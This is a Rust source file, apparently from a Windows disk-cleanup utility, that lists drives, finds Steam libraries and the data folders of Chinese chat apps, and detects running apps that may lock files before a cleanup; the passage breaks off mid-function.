use crate::exec::ComStaGuard;
use crate::model::{AppInfo, DiskInfo};
use crate::util::{
    canonical_key, expand_env, fmt_size, has_reparse_ancestor_or_self, is_fixed_drive_letter,
    is_reparse_point, to_mb,
};
use std::collections::HashSet;
use std::ffi::OsString;
use std::os::windows::ffi::OsStrExt;
use std::path::{Path, PathBuf};
use windows::core::{Interface, HSTRING, PCWSTR};
use windows::Win32::Foundation::CloseHandle;
use windows::Win32::System::Com::{CoCreateInstance, IPersistFile, CLSCTX_INPROC_SERVER, STGM_READ};
use windows::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS,
};
use windows::Win32::UI::Shell::{IShellLinkW, ShellExecuteExW, ShellLink, SHELLEXECUTEINFOW, SLGP_RAWPATH};
use winreg::enums::*;
use winreg::RegKey;

#[link(name = "kernel32")]
extern "system" {
    fn GetLogicalDrives() -> u32;
    fn GetDiskFreeSpaceExW(
        dir: *const u16,
        free_avail: *mut u64,
        total: *mut u64,
        total_free: *mut u64,
    ) -> i32;
    fn GetVolumeInformationW(
        root: *const u16,
        vol_name: *mut u16,
        vol_size: u32,
        serial: *mut u32,
        max_comp: *mut u32,
        flags: *mut u32,
        fs_name: *mut u16,
        fs_size: u32,
    ) -> i32;
}

fn wide(s: &str) -> Vec<u16> {
    OsString::from(s).encode_wide().chain(Some(0)).collect()
}

/// 严格查询固定本地磁盘文件系统与容量（检查 GetVolumeInformationW 返回值，失败返回 None）
pub fn disk_space_bytes(drive: &str) -> Option<(String, u64, u64)> {
    let letter = drive.trim().trim_end_matches('\\').trim_end_matches(':');
    if letter.len() != 1 {
        return None;
    }
    let ch = letter.chars().next()?.to_ascii_uppercase();
    if !ch.is_ascii_alphabetic() || !is_fixed_drive_letter(ch) {
        return None;
    }
    let root = format!("{}:\\", ch);
    let w = wide(&root);
    let (mut free_avail, mut total, mut total_free) = (0u64, 0u64, 0u64);
    let ok = unsafe {
        GetDiskFreeSpaceExW(w.as_ptr(), &mut free_avail, &mut total, &mut total_free)
    };
    if ok == 0 || total == 0 {
        return None;
    }
    let mut fs_buf = [0u16; 64];
    let mut name_buf = [0u16; 128];
    let (mut serial, mut max_comp, mut flags) = (0u32, 0u32, 0u32);
    let vol_ok = unsafe {
        GetVolumeInformationW(
            w.as_ptr(),
            name_buf.as_mut_ptr(),
            name_buf.len() as u32,
            &mut serial,
            &mut max_comp,
            &mut flags,
            fs_buf.as_mut_ptr(),
            fs_buf.len() as u32,
        )
    };
    if vol_ok == 0 {
        return None;
    }
    let fs_len = fs_buf.iter().position(|&c| c == 0).unwrap_or(fs_buf.len());
    let fs = String::from_utf16_lossy(&fs_buf[..fs_len]).trim().to_string();
    if fs.is_empty() {
        return None;
    }
    Some((fs, total, free_avail))
}

pub fn disks() -> Vec<DiskInfo> {
    let mask = unsafe { GetLogicalDrives() };
    let mut out = Vec::new();
    for i in 0..26 {
        if mask & (1 << i) == 0 {
            continue;
        }
        let letter = (b'A' + i as u8) as char;
        let Some((fs, total, free)) = disk_space_bytes(&letter.to_string()) else {
            continue;
        };
        out.push(DiskInfo {
            drive: format!("{}:", letter),
            fs,
            total_gb: (total as f64 / 1073741824.0 * 10.0).round() / 10.0,
            free_gb: (free as f64 / 1073741824.0 * 10.0).round() / 10.0,
            used_gb: (total.saturating_sub(free) as f64 / 1073741824.0 * 10.0).round() / 10.0,
        });
    }
    out
}

pub fn open_in_explorer(path: &str) -> Result<(), String> {
    let clean = crate::util::validate_local_abs_path(path)?;
    let p = Path::new(&clean);
    if !p.exists() {
        return Err(format!("路径不存在：{}", clean));
    }
    let (file, params) = if p.is_file() {
        ("explorer.exe".to_string(), format!("/select,\"{}\"", clean))
    } else {
        ("explorer.exe".to_string(), format!("\"{}\"", clean))
    };
    let verb = wide("open");
    let f = wide(&file);
    let a = wide(&params);
    let mut info: SHELLEXECUTEINFOW = unsafe { std::mem::zeroed() };
    info.cbSize = std::mem::size_of::<SHELLEXECUTEINFOW>() as u32;
    info.lpVerb = PCWSTR(verb.as_ptr());
    info.lpFile = PCWSTR(f.as_ptr());
    info.lpParameters = PCWSTR(a.as_ptr());
    info.nShow = 1;
    unsafe { ShellExecuteExW(&mut info) }.map_err(|e| e.to_string())
}

fn is_valid_steam_library(root: &Path) -> bool {
    let sa = root.join("steamapps");
    if !sa.is_dir() || has_reparse_ancestor_or_self(&sa) {
        return false;
    }
    if sa.join("libraryfolders.vdf").is_file() {
        return true;
    }
    std::fs::read_dir(&sa)
        .ok()
        .map(|rd| {
            rd.flatten().any(|e| {
                let n = e.file_name().to_string_lossy().to_lowercase();
                n.starts_with("appmanifest_") && n.ends_with(".acf")
            })
        })
        .unwrap_or(false)
}

/// 动态探测 Steam 根目录及经校验的 libraryfolders.vdf 游戏库目录
pub fn steam_libraries() -> Vec<PathBuf> {
    let mut roots: Vec<PathBuf> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    let mut add_if_valid = |p: PathBuf| {
        if is_valid_steam_library(&p) && seen.insert(canonical_key(&p)) {
            roots.push(p);
        }
    };

    if let Ok(hkcu) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(r"Software\Valve\Steam") {
        if let Ok(sp) = hkcu.get_value::<String, _>("SteamPath") {
            add_if_valid(PathBuf::from(sp.replace('/', "\\")));
        }
    }
    if let Ok(hklm) = RegKey::predef(HKEY_LOCAL_MACHINE).open_subkey(r"SOFTWARE\WOW6432Node\Valve\Steam") {
        if let Ok(sp) = hklm.get_value::<String, _>("InstallPath") {
            add_if_valid(PathBuf::from(sp));
        }
    }
    drop(add_if_valid);

    let initial = roots.clone();
    for r in initial {
        let vdf = r.join("steamapps").join("libraryfolders.vdf");
        let Ok(txt) = std::fs::read_to_string(&vdf) else {
            continue;
        };
        for line in txt.lines() {
            let trimmed = line.trim();
            if let Some(rest) = trimmed.strip_prefix("\"path\"") {
                let val = rest.trim().trim_matches('"').replace("\\\\", "\\");
                if !val.is_empty() {
                    let p = PathBuf::from(val);
                    if is_valid_steam_library(&p) && seen.insert(canonical_key(&p)) {
                        roots.push(p);
                    }
                }
            }
        }
    }
    roots
}

fn is_valid_wechat_v3_root(p: &Path) -> bool {
    if !p.is_dir() || has_reparse_ancestor_or_self(p) {
        return false;
    }
    p.join("All Users").is_dir()
        || std::fs::read_dir(p)
            .ok()
            .map(|rd| rd.flatten().any(|e| e.path().join("FileStorage").is_dir()))
            .unwrap_or(false)
}

struct BlockingAppRule {
    id: &'static str,
    name: &'static str,
    is_chat: bool,
    path_hints: &'static [&'static str],
    exes: &'static [&'static str],
}

const BLOCKING_APP_RULES: &[BlockingAppRule] = &[
    BlockingAppRule {
        id: "wechat",
        name: "微信",
        is_chat: true,
        path_hints: &["wechat", "xwechat", "weixin"],
        exes: &["wechat.exe", "weixin.exe", "wechatappex.exe", "wechatplayer.exe"],
    },
    BlockingAppRule {
        id: "qq",
        name: "QQ",
        is_chat: true,
        path_hints: &["tencent files", "\\qq\\", "\\qqnt\\", "qqguild", "\\tim\\"],
        exes: &["qq.exe", "qqsc.exe", "tim.exe"],
    },
    BlockingAppRule {
        id: "wxwork",
        name: "企业微信",
        is_chat: true,
        path_hints: &["wxwork"],
        exes: &["wxwork.exe", "wxworkweb.exe"],
    },
    BlockingAppRule {
        id: "feishu",
        name: "飞书",
        is_chat: true,
        path_hints: &["feishu", "larkshell", "\\lark\\"],
        exes: &["feishu.exe", "lark.exe"],
    },
    BlockingAppRule {
        id: "dingtalk",
        name: "钉钉",
        is_chat: true,
        path_hints: &["dingtalk"],
        exes: &["dingtalk.exe"],
    },
    BlockingAppRule {
        id: "wemeet",
        name: "腾讯会议",
        is_chat: false,
        path_hints: &["wemeet"],
        exes: &["wemeetapp.exe", "wemeet.exe"],
    },
    BlockingAppRule {
        id: "telegram",
        name: "Telegram",
        is_chat: true,
        path_hints: &["telegram desktop"],
        exes: &["telegram.exe"],
    },
    BlockingAppRule {
        id: "discord",
        name: "Discord",
        is_chat: true,
        path_hints: &["\\discord\\"],
        exes: &["discord.exe"],
    },
    BlockingAppRule {
        id: "edge",
        name: "Microsoft Edge",
        is_chat: false,
        path_hints: &["\\microsoft\\edge\\"],
        exes: &["msedge.exe"],
    },
    BlockingAppRule {
        id: "chrome",
        name: "Google Chrome",
        is_chat: false,
        path_hints: &["\\google\\chrome\\"],
        exes: &["chrome.exe"],
    },
    BlockingAppRule {
        id: "quark",
        name: "夸克浏览器",
        is_chat: false,
        path_hints: &["\\quark\\"],
        exes: &["quark.exe"],
    },
    BlockingAppRule {
        id: "roxybrowser",
        name: "RoxyBrowser",
        is_chat: false,
        path_hints: &["roxybrowser"],
        exes: &["roxybrowser.exe"],
    },
    BlockingAppRule {
        id: "brave",
        name: "Brave 浏览器",
        is_chat: false,
        path_hints: &["brave-browser"],
        exes: &["brave.exe"],
    },
    BlockingAppRule {
        id: "firefox",
        name: "Firefox",
        is_chat: false,
        path_hints: &["mozilla\\firefox"],
        exes: &["firefox.exe"],
    },
    BlockingAppRule {
        id: "wegame",
        name: "WeGame",
        is_chat: false,
        path_hints: &["\\wegame\\"],
        exes: &["wegame.exe", "tgp_daemon.exe", "rail.exe"],
    },
    BlockingAppRule {
        id: "steam",
        name: "Steam",
        is_chat: false,
        path_hints: &["\\steam\\"],
        exes: &["steam.exe", "steamwebhelper.exe"],
    },
    BlockingAppRule {
        id: "kugou",
        name: "酷狗音乐",
        is_chat: false,
        path_hints: &["kugou"],
        exes: &["kugou.exe"],
    },
    BlockingAppRule {
        id: "cloudmusic",
        name: "网易云音乐",
        is_chat: false,
        path_hints: &["cloudmusic"],
        exes: &["cloudmusic.exe"],
    },
    BlockingAppRule {
        id: "thunder",
        name: "迅雷",
        is_chat: false,
        path_hints: &["thunder network", "\\thunder\\"],
        exes: &["thunder.exe", "downloadsdkserver.exe"],
    },
    BlockingAppRule {
        id: "jianying",
        name: "剪映专业版",
        is_chat: false,
        path_hints: &["jianyingpro"],
        exes: &["jianyingpro.exe"],
    },
    BlockingAppRule {
        id: "baidunetdisk",
        name: "百度网盘",
        is_chat: false,
        path_hints: &["baidunetdisk", "\\baidu\\"],
        exes: &["baidunetdisk.exe", "baidunetdiskhost.exe"],
    },
    BlockingAppRule {
        id: "notion",
        name: "Notion",
        is_chat: false,
        path_hints: &["\\notion\\"],
        exes: &["notion.exe"],
    },
    BlockingAppRule {
        id: "wps",
        name: "WPS Office",
        is_chat: false,
        path_hints: &["\\kingsoft\\"],
        exes: &["wps.exe", "et.exe", "wpp.exe", "wpsoffice.exe"],
    },
];

/// 仅允许通过确认清理弹窗一键关闭的已知桌面应用可执行文件名白名单（绝不含系统进程或 Cleara 自身）
pub fn is_known_blocking_exe(exe_lower: &str) -> bool {
    BLOCKING_APP_RULES
        .iter()
        .any(|r| r.exes.iter().any(|e| *e == exe_lower))
}

/// 根据本次清理涉及的路径，单次快照探测正在运行且可能占用这些目录/数据库的桌面软件（<1ms）
pub fn detect_running_blocking_apps(
    target_paths: &[String],
    include_all_chat: bool,
) -> Vec<crate::model::BlockingApp> {
    let lower_paths: Vec<String> = target_paths
        .iter()
        .map(|p| p.replace('/', "\\").to_ascii_lowercase())
        .collect();
    let active_rules: Vec<&BlockingAppRule> = BLOCKING_APP_RULES
        .iter()
        .filter(|rule| {
            (include_all_chat && rule.is_chat)
                || lower_paths
                    .iter()
                    .any(|p| rule.path_hints.iter().any(|h| p.contains(h)))
        })
        .collect();
    if active_rules.is_empty() {
        return Vec::new();
    }

    let Ok(snap) = (unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) }) else {
        return Vec::new();
    };
    struct HandleGuard(windows::Win32::Foundation::HANDLE);
    impl Drop for HandleGuard {
        fn drop(&mut self) {
            unsafe {
                let _ = CloseHandle(self.0);
            }
        }
    }
    let _g = HandleGuard(snap);
    let mut pe = PROCESSENTRY32W {
        dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
        ..Default::default()
    };
    let mut exe_counts: std::collections::HashMap<String, usize> = std::collections::HashMap::new();
    let mut ok = unsafe { Process32FirstW(snap, &mut pe).is_ok() };
    while ok {
        let len = pe.szExeFile.iter().position(|&c| c == 0).unwrap_or(pe.szExeFile.len());
        let exe = String::from_utf16_lossy(&pe.szExeFile[..len]).to_ascii_lowercase();
        *exe_counts.entry(exe).or_insert(0) += 1;
        ok = unsafe { Process32NextW(snap, &mut pe).is_ok() };
    }

    let mut out = Vec::new();
    for rule in active_rules {
        let mut running_exes = Vec::new();
        let mut total_pids = 0usize;
        for &e in rule.exes {
            if let Some(&cnt) = exe_counts.get(e) {
                if cnt > 0 {
                    running_exes.push(e.to_string());
                    total_pids += cnt;
                }
            }
        }
        if total_pids > 0 {
            out.push(crate::model::BlockingApp {
                id: rule.id.to_string(),
                name: rule.name.to_string(),
                exe_names: rule.exes.iter().map(|s| s.to_string()).collect(),
                pid_count: total_pids,
            });
        }
    }
    out
}

/// 快速探测当前正在运行的聊天软件（单次进程快照 <1ms），用于在清理聊天记录/媒体前提醒用户先退出防占用
pub fn running_chat_app_names() -> Vec<String> {
    let Ok(snap) = (unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) }) else {
        return Vec::new();
    };
    struct HandleGuard(windows::Win32::Foundation::HANDLE);
    impl Drop for HandleGuard {
        fn drop(&mut self) {
            unsafe {
                let _ = CloseHandle(self.0);
            }
        }
    }
    let _g = HandleGuard(snap);
    let mut pe = PROCESSENTRY32W {
        dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
        ..Default::default()
    };
    let mut found: Vec<String> = Vec::new();
    let mut ok = unsafe { Process32FirstW(snap, &mut pe).is_ok() };
    while ok {
        let len = pe.szExeFile.iter().position(|&c| c == 0).unwrap_or(pe.szExeFile.len());
        let exe = String::from_utf16_lossy(&pe.szExeFile[..len]).to_ascii_lowercase();
        let label = match exe.as_str() {
            "wechat.exe" | "weixin.exe" => Some("微信"),
            "qq.exe" | "qqsc.exe" | "tim.exe" => Some("QQ"),
            "wxwork.exe" => Some("企业微信"),
            "feishu.exe" | "lark.exe" => Some("飞书"),
            "dingtalk.exe" => Some("钉钉"),
            _ => None,
        };
        if let Some(lbl) = label {
            if !found.iter().any(|x| x == lbl) {
                found.push(lbl.to_string());
            }
        }
        ok = unsafe { Process32NextW(snap, &mut pe).is_ok() };
    }
    found
}

fn is_valid_wechat_v4_root(p: &Path) -> bool {
    if !p.is_dir() || has_reparse_ancestor_or_self(p) {
        return false;
    }
    p.join("all_users").is_dir()
        || std::fs::read_dir(p)
            .ok()
            .map(|rd| {
                rd.flatten().any(|e| {
                    let ep = e.path();
                    ep.join("db_storage").is_dir() || ep.join("msg").is_dir()
                })
            })
            .unwrap_or(false)
}

/// 在系统盘非系统区与用户主目录下（深度 1～2 层）补扫自定义或历史遗留的聊天软件数据目录（如 C:\WeChat Files、C:\Tencent Files、C:\Users\me\Tencent Files）
fn scan_system_drive_social_dirs(target_names: &[&str]) -> Vec<PathBuf> {
    let mut found = Vec::new();
    let sys_drv = std::env::var("SystemDrive")
        .ok()
        .filter(|s| s.len() == 2 && s.as_bytes()[1] == b':')
        .unwrap_or_else(|| "C:".into())
        .to_ascii_uppercase();
    let mut roots_to_scan: Vec<(PathBuf, bool)> = vec![(PathBuf::from(format!("{}\\", sys_drv)), true)];
    if let Ok(home) = std::env::var("USERPROFILE") {
        let hp = PathBuf::from(home);
        if hp.is_dir() && !has_reparse_ancestor_or_self(&hp) {
            roots_to_scan.push((hp, false));
        }
    }
    for (base, is_drive_root) in roots_to_scan {
        if !base.is_dir() || has_reparse_ancestor_or_self(&base) {
            continue;
        }
        let Ok(rd1) = std::fs::read_dir(&base) else { continue };
        for e1 in rd1.flatten() {
            let p1 = e1.path();
            if is_reparse_point(&p1) || !p1.is_dir() {
                continue;
            }
            let n1 = e1.file_name().to_string_lossy().to_ascii_lowercase();
            if is_drive_root {
                if matches!(
                    n1.as_str(),
                    "$recycle.bin"
                        | "system volume information"
                        | "windows"
                        | "program files"
                        | "program files (x86)"
                        | "programdata"
                        | "recovery"
                        | "perflogs"
                        | "efi"
                        | "boot"
                        | "users"
                ) {
                    continue;
                }
            } else if n1.starts_with('.')
                || matches!(n1.as_str(), "appdata" | "onedrive" | "contacts" | "favorites" | "searches")
            {
                continue;
            }
            if target_names.iter().any(|t| n1 == *t) {
                found.push(p1);
                continue;
            }
            if let Ok(rd2) = std::fs::read_dir(&p1) {
                for e2 in rd2.flatten().take(96) {
                    let p2 = e2.path();
                    if is_reparse_point(&p2) || !p2.is_dir() {
                        continue;
                    }
                    let n2 = e2.file_name().to_string_lossy().to_ascii_lowercase();
                    if target_names.iter().any(|t| n2 == *t) {
                        found.push(p2);
                    }
                }
            }
        }
    }
    found
}

fn scan_non_system_drive_dirs(target_names: &[&str]) -> Vec<PathBuf> {
    let mut found = Vec::new();
    let sys_drv = std::env::var("SystemDrive")
        .ok()
        .filter(|s| s.len() == 2 && s.as_bytes()[1] == b':')
        .unwrap_or_else(|| "C:".into())
        .to_ascii_uppercase();
    for d in disks() {
        let drv = d.drive.to_ascii_uppercase();
        if drv == sys_drv {
            continue;
        }
        let root = PathBuf::from(format!("{}\\", drv));
        if !root.is_dir() || has_reparse_ancestor_or_self(&root) {
            continue;
        }
        let Ok(rd1) = std::fs::read_dir(&root) else { continue };
        for e1 in rd1.flatten() {
            let p1 = e1.path();
            if is_reparse_point(&p1) || !p1.is_dir() {
                continue;
            }
            let n1 = e1.file_name().to_string_lossy().to_ascii_lowercase();
            if matches!(
                n1.as_str(),
                "$recycle.bin"
                    | "system volume information"
                    | "windows"
                    | "program files"
                    | "program files (x86)"
                    | "programdata"
                    | "recovery"
                    | "perflogs"
                    | "efi"
                    | "boot"
            ) {
                continue;
            }
            if target_names.iter().any(|t| n1 == *t) {
                found.push(p1);
                continue;
            }
            // 再下探 1 层（如 D:\Documents\WeChat Files、D:\Tencent\Tencent Files、E:\AppData\WeChat Files）
            if let Ok(rd2) = std::fs::read_dir(&p1) {
                for e2 in rd2.flatten().take(96) {
                    let p2 = e2.path();
                    if is_reparse_point(&p2) || !p2.is_dir() {
                        continue;
                    }
                    let n2 = e2.file_name().to_string_lossy().to_ascii_lowercase();
                    if target_names.iter().any(|t| n2 == *t) {
                        found.push(p2);
                    }
                }
            }
        }
    }
    found
}

/// 单次跨盘目录遍历同时汇总 5 大聊天软件的数据根目录（避免深度扫描重复扫 5 遍所有盘符）
#[derive(Default)]
pub struct ChatAppRoots {
    pub wechat_v3: Vec<PathBuf>,
    pub wechat_v4: Vec<PathBuf>,
    pub qq: Vec<PathBuf>,
    pub wxwork: Vec<PathBuf>,
    pub feishu: Vec<PathBuf>,
    pub dingtalk: Vec<PathBuf>,
}

fn collect_wechat_roots(discovered: &[PathBuf]) -> (Vec<PathBuf>, Vec<PathBuf>) {
    let mut v3_roots = Vec::new();
    let mut v4_roots = Vec::new();
    let mut seen = HashSet::new();

    let doc_dir = dirs::document_dir()
        .or_else(|| std::env::var("USERPROFILE").ok().map(|u| PathBuf::from(u).join("Documents")));
    if let Some(ref d) = doc_dir {
        let p = d.join("WeChat Files");
        if is_valid_wechat_v3_root(&p) && seen.insert(canonical_key(&p)) {
            v3_roots.push(p);
        }
        let p4 = d.join("xwechat_files");
        if is_valid_wechat_v4_root(&p4) && seen.insert(canonical_key(&p4)) {
            v4_roots.push(p4);
        }
    }
    if let Ok(appdata) = std::env::var("APPDATA") {
        let ini = PathBuf::from(&appdata).join(r"Tencent\WeChat\All Users\config\3ebffe94.ini");
        if let Ok(bytes) = std::fs::read(&ini) {
            let txt = String::from_utf8_lossy(&bytes);
            let line = txt.trim().trim_matches('\0').trim();
            if !line.is_empty() && !line.eq_ignore_ascii_case("MyDocument:") {
                let base = PathBuf::from(line);
                let cand = if base.join("WeChat Files").is_dir() {
                    base.join("WeChat Files")
                } else {
                    base
                };
                if is_valid_wechat_v3_root(&cand) && seen.insert(canonical_key(&cand)) {
                    v3_roots.push(cand);
                }
            }
        }
        let xcfg = PathBuf::from(&appdata).join(r"Tencent\xwechat\config");
        if let Ok(rd) = std::fs::read_dir(&xcfg) {
            for e in rd.flatten() {
                let ep = e.path();
                if ep.extension().and_then(|s| s.to_str()).map(|s| s.eq_ignore_ascii_case("ini")) != Some(true) {
                    continue;
                }
                let Ok(bytes) = std::fs::read(&ep) else { continue };
                for raw in String::from_utf8_lossy(&bytes).lines() {
                    let s = raw.trim().trim_matches('\0').trim();
                    if s.len() < 4 || s.as_bytes().get(1) != Some(&b':') {
                        continue;
                    }
                    let base = PathBuf::from(s);
                    let cand = if base.join("xwechat_files").is_dir() {
                        base.join("xwechat_files")
                    } else {
                        base
                    };
                    if is_valid_wechat_v4_root(&cand) && seen.insert(canonical_key(&cand)) {
                        v4_roots.push(cand);
                    }
                }
            }
        }
    }
    for cand in discovered {
        if is_valid_wechat_v3_root(cand) && seen.insert(canonical_key(cand)) {
            v3_roots.push(cand.clone());
        } else if is_valid_wechat_v4_root(cand) && seen.insert(canonical_key(cand)) {
            v4_roots.push(cand.clone());
        }
    }
    (v3_roots, v4_roots)
}

pub fn wechat_roots() -> (Vec<PathBuf>, Vec<PathBuf>) {
    let mut discovered = scan_system_drive_social_dirs(&["wechat files", "xwechat_files"]);
    discovered.extend(scan_non_system_drive_dirs(&["wechat files", "xwechat_files"]));
    collect_wechat_roots(&discovered)
}

fn is_valid_qq_root(p: &Path) -> bool {
    if !p.is_dir() || has_reparse_ancestor_or_self(p) {
        return false;
    }
    p.join("All Users").is_dir()
        || std::fs::read_dir(p)
            .ok()
            .map(|rd| {
                rd.flatten().any(|e| {
                    let ep = e.path();
                    ep.is_dir()
                        && (ep.join("nt_qq").is_dir()
                            || ep.join("FileRecv").is_dir()
                            || ep.join("Image").is_dir()
                            || ep.join("Audio").is_dir()
                            || ep.join("Video").is_dir()
                            || ep.join("Msg3.0.db").is_file()
                            || ep.join("Msg2.0.db").is_file())
                })
            })
            .unwrap_or(false)
}

/// 跨盘符探测 QQ / QQNT 数据目录（Documents\Tencent Files、UserDataInfo.ini、注册表、C 盘自定义目录与其他盘目录）
fn collect_qq_roots(discovered: &[PathBuf]) -> Vec<PathBuf> {
    let mut roots = Vec::new();
    let mut seen = HashSet::new();
    let mut push_cand = |base: PathBuf| {
        let cand = if base.join("Tencent Files").is_dir() {
            base.join("Tencent Files")
        } else {
            base
        };
        if is_valid_qq_root(&cand) && seen.insert(canonical_key(&cand)) {
            roots.push(cand);
        }
    };
    let doc_dir = dirs::document_dir()
        .or_else(|| std::env::var("USERPROFILE").ok().map(|u| PathBuf::from(u).join("Documents")));
    if let Some(ref d) = doc_dir {
        push_cand(d.join("Tencent Files"));
    }
    let mut ini_candidates: Vec<PathBuf> = Vec::new();
    if let Ok(public_dir) = std::env::var("PUBLIC") {
        ini_candidates.push(PathBuf::from(public_dir).join(r"Documents\Tencent\QQ\UserDataInfo.ini"));
    }
    if let Ok(appdata) = std::env::var("APPDATA") {
        ini_candidates.push(PathBuf::from(appdata).join(r"Tencent\QQ\UserDataInfo.ini"));
    }
    for ini in ini_candidates {
        if let Ok(bytes) = std::fs::read(&ini) {
            let txt = String::from_utf8_lossy(&bytes);
            for line in txt.lines() {
                if let Some((_, rhs)) = line.split_once('=') {
                    let trimmed = rhs.trim().trim_matches('\0').trim();
                    if trimmed.len() >= 3 && trimmed.as_bytes().get(1) == Some(&b':') {
                        push_cand(PathBuf::from(trimmed));
                    }
                }
            }
        }
    }
    for reg_path in [r"Software\Tencent\QQ2009", r"Software\Tencent\QQNT"] {
        if let Ok(hkcu) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(reg_path) {
            for val_name in ["UserDataSavePath", "filesavepath", "DataPath"] {
                if let Ok(loc) = hkcu.get_value::<String, _>(val_name) {
                    let s = loc.trim();
                    if s.len() >= 3 && s.as_bytes().get(1) == Some(&b':') {
                        push_cand(PathBuf::from(s));
                    }
                }
            }
        }
    }
    for cand in discovered {
        push_cand(cand.clone());
    }
    roots
}

fn is_valid_wxwork_root(p: &Path) -> bool {
    if !p.is_dir() || has_reparse_ancestor_or_self(p) {
        return false;
    }
    p.join("Global").is_dir()
        || std::fs::read_dir(p)
            .ok()
            .map(|rd| {
                rd.flatten()
                    .any(|e| e.path().join("Cache").is_dir() || e.path().join("Data").is_dir())
            })
            .unwrap_or(false)
}

/// 跨盘符探测企业微信数据目录
fn collect_wxwork_roots(discovered: &[PathBuf]) -> Vec<PathBuf> {
    let mut roots = Vec::new();
    let mut seen = HashSet::new();
    let mut push_cand = |base: PathBuf| {
        let cand = if base.join("WXWork").is_dir() {
            base.join("WXWork")
        } else {
            base
        };
        if is_valid_wxwork_root(&cand) && seen.insert(canonical_key(&cand)) {
            roots.push(cand);
        }
    };
    let doc_dir = dirs::document_dir()
        .or_else(|| std::env::var("USERPROFILE").ok().map(|u| PathBuf::from(u).join("Documents")));
    if let Some(ref d) = doc_dir {
        push_cand(d.join("WXWork"));
    }
    if let Ok(hkcu) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(r"Software\Tencent\WXWork") {
        if let Ok(loc) = hkcu.get_value::<String, _>("DataLocationPath") {
            let s = loc.trim();
            if s.len() >= 3 && s.as_bytes().get(1) == Some(&b':') {
                push_cand(PathBuf::from(s));
            }
        }
    }
    for cand in discovered {
        push_cand(cand.clone());
    }
    roots
}

/// 跨盘符探测飞书（LarkShell / Feishu）数据目录
fn collect_feishu_roots(discovered: &[PathBuf]) -> Vec<PathBuf> {
    let mut roots = Vec::new();
    let mut seen = HashSet::new();
    let mut push_if = |p: PathBuf| {
        if p.is_dir() && !has_reparse_ancestor_or_self(&p) && seen.insert(canonical_key(&p)) {
            roots.push(p);
        }
    };
    if let Ok(ap) = std::env::var("APPDATA") {
        push_if(PathBuf::from(&ap).join("LarkShell"));
        push_if(PathBuf::from(&ap).join("Feishu"));
    }
    if let Ok(la) = std::env::var("LOCALAPPDATA") {
        push_if(PathBuf::from(&la).join("LarkShell"));
        push_if(PathBuf::from(&la).join("Feishu"));
    }
    for cand in discovered {
        push_if(cand.clone());
    }
    roots
}

/// 跨盘符探测钉钉数据目录
fn collect_dingtalk_roots(discovered: &[PathBuf]) -> Vec<PathBuf> {
    let mut roots = Vec::new();
    let mut seen = HashSet::new();
    let mut push_if = |p: PathBuf| {
        if p.is_dir() && !has_reparse_ancestor_or_self(&p) && seen.insert(canonical_key(&p)) {
            roots.push(p);
        }
    };
    if let Ok(ap) = std::env::var("APPDATA") {
        push_if(PathBuf::from(&ap).join("DingTalk"));
    }
    if let Ok(la) = std::env::var("LOCALAPPDATA") {
        push_if(PathBuf::from(&la).join("DingTalk"));
    }
    let doc_dir = dirs::document_dir()
        .or_else(|| std::env::var("USERPROFILE").ok().map(|u| PathBuf::from(u).join("Documents")));
    if let Some(ref d) = doc_dir {
        push_if(d.join("DingTalk"));
    }
    for cand in discovered {
        push_if(cand.clone());
    }
    roots
}

/// 单次全盘目录发现，一次性汇总微信/QQ/企微/飞书/钉钉数据目录（将 5 次跨盘扫描降为 1 次）
pub fn all_chat_app_roots() -> ChatAppRoots {
    const ALL_TARGETS: &[&str] = &[
        "wechat files",
        "xwechat_files",
        "tencent files",
        "wxwork",
        "larkshell",
        "feishu",
        "dingtalk",
    ];
    let mut wx_cands = Vec::new();
    let mut qq_cands = Vec::new();
    let mut wxw_cands = Vec::new();
    let mut fs_cands = Vec::new();
    let mut dt_cands = Vec::new();

    for p in scan_system_drive_social_dirs(ALL_TARGETS)
        .into_iter()
        .chain(scan_non_system_drive_dirs(ALL_TARGETS))
    {
        let name = p
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        match name.as_str() {
            "wechat files" | "xwechat_files" => wx_cands.push(p),
            "tencent files" => qq_cands.push(p),
            "wxwork" => wxw_cands.push(p),
            "larkshell" | "feishu" => fs_cands.push(p),
            "dingtalk" => dt_cands.push(p),
            _ => {}
        }
    }

    let (wechat_v3, wechat_v4) = collect_wechat_roots(&wx_cands);
    ChatAppRoots {
        wechat_v3,
        wechat_v4,
        qq: collect_qq_roots(&qq_cands),
        wxwork: collect_wxwork_roots(&wxw_cands),
        feishu: collect_feishu_roots(&fs_cands),
        dingtalk: collect_dingtalk_roots(&dt_cands),
    }
}

fn is_helper_exe_name(low: &str) -> bool {
    low.starts_with("unins")
        || low.starts_with("uninstall")
        || low.contains("crashhandler")
        || low.contains("crashreporter")
        || low.contains("vcredist")
        || low.contains("vc_redist")
        || low.contains("dxsetup")
        || low.contains("updater")
        || low.contains("update.exe")
        || low == "setup.exe"
        || low == "msiexec.exe"
}

fn find_best_exe_in_dir(dir: &Path, app_name: &str) -> Option<String> {
    if !dir.is_dir() || is_reparse_point(dir) {
        return None;
    }
    let name_tokens: Vec<String> = app_name
        .to_ascii_lowercase()
        .split(|c: char| !c.is_ascii_alphanumeric())
        .filter(|s| s.len() >= 3)
        .map(str::to_string)
        .collect();
    let mut best: Option<(i32, u64, String)> = None;
    let mut scan_folder = |folder: &Path, bonus: i32| {
        let Ok(rd) = std::fs::read_dir(folder) else { return };
        for e in rd.flatten().take(48) {
            let p = e.path();
            if !p.is_file() || is_reparse_point(&p) {
                continue;
            }
            let fname = e.file_name().to_string_lossy().to_string();
            let low = fname.to_ascii_lowercase();
            if !low.ends_with(".exe") {
                continue;
            }
            let sz = e.metadata().map(|m| m.len()).unwrap_or(0);
            let mut score = bonus;
            if is_helper_exe_name(&low) {
                score -= 100;
            }
            let stem = low.trim_end_matches(".exe");
            if name_tokens.iter().any(|t| stem.contains(t)) {
                score += 40;
            }
            let p_str = p.to_string_lossy().to_string();
            let replace = match &best {
